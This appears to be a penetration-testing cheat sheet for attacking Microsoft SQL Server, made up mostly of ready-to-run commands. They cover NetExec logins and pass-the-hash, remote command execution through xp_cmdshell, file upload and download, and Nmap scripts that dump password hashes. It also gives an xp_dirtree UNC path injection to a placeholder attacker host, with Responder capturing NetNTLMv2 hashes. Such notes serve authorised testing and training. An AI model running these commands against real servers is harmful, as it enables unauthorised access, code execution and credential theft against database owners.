# MSSQL


MSSQL commonly listens on TCP 1433. Confirm the authentication mode, database access, and whether `xp_cmdshell` is available before attempting execution.

## NetExec Authentication and Information

```bash
nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>'
nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -d '<DATABASE>'
```

Pass-the-Hash:

```bash
nxc mssql <TARGET_IP> -u '<USERNAME>' -H '<NT_HASH>'
```

## Command Execution

Command execution uses `xp_cmdshell`:

```bash
nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -x 'whoami'
nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  -x 'powershell -c Get-Host'
```

## File Operations

Download a file:

```bash
nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --get-file '<REMOTE_FILE>' '<LOCAL_OUTPUT>'
```

Upload a file:

```bash
nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --put-file '<LOCAL_FILE>' '<REMOTE_PATH>'
```

## Database Queries

```bash
nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  -q 'SELECT @@VERSION'

nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --query 'SELECT name FROM sys.databases'
```

## Notes

* Use `-d '<DATABASE>'` when a query or action must run in a specific database.
* `xp_cmdshell` execution runs in the SQL service context unless a higher-privilege path is found.
* Record the database, query, and returned output together.
* Do not publish connection strings, credentials, or real database contents.


## Default System Databases

| Database | Description |
| :--- | :--- |
| `master` | Tracks all system information for an SQL server instance |
| `model` | Template database for every newly created database |
| `msdb` | Used by SQL Server Agent to schedule jobs & alerts |
| `tempdb` | Stores temporary objects |
| `resource` | Read-only database containing system objects |

## Dangerous Settings

- Clients not enforcing encryption when connecting
- Self-signed certificates (can be spoofed)
- Named pipes enabled
- Weak or default `sa` credentials

## Nmap & Metasploit Footprinting

```bash
sudo nmap --script ms-sql-info,ms-sql-empty-password,ms-sql-xp-cmdshell,ms-sql-config,ms-sql-ntlm-info,ms-sql-tables,ms-sql-hasdbaccess,ms-sql-dac,ms-sql-dump-hashes --script-args mssql.instance-port=1433,mssql.username=sa,mssql.password=,mssql.instance-name=MSSQLSERVER -sV -p 1433 <TARGET_IP>
```

Metasploit `mssql_ping`:

```text
use auxiliary/scanner/mssql/mssql_ping
set RHOSTS <TARGET_IP>
run
```

## `mssqlclient.py` & Post-Exploitation

```bash
python3 mssqlclient.py Administrator@<TARGET_IP> -windows-auth
impacket-mssqlclient <DOMAIN>/<USER>:<PASS>@<TARGET_IP> -windows-auth
```

### `xp_cmdshell` (RCE)

```sql
enable_xp_cmdshell
xp_cmdshell whoami
```

### UNC Path Injection (`xp_dirtree`)

Capture NetNTLMv2 hash with Responder:

```bash
sudo responder -I tun0
```

```sql
xp_dirtree //<ATTACKER_IP>/doesnotexists
exec master.sys.xp_dirtree '\\<ATTACKER_IP>\doesnotexists',1,1
```

### File Existence Check

```sql
xp_fileexist 'C:\'
SELECT * FROM sys.dm_os_file_exists ('adsnt.dll')
```
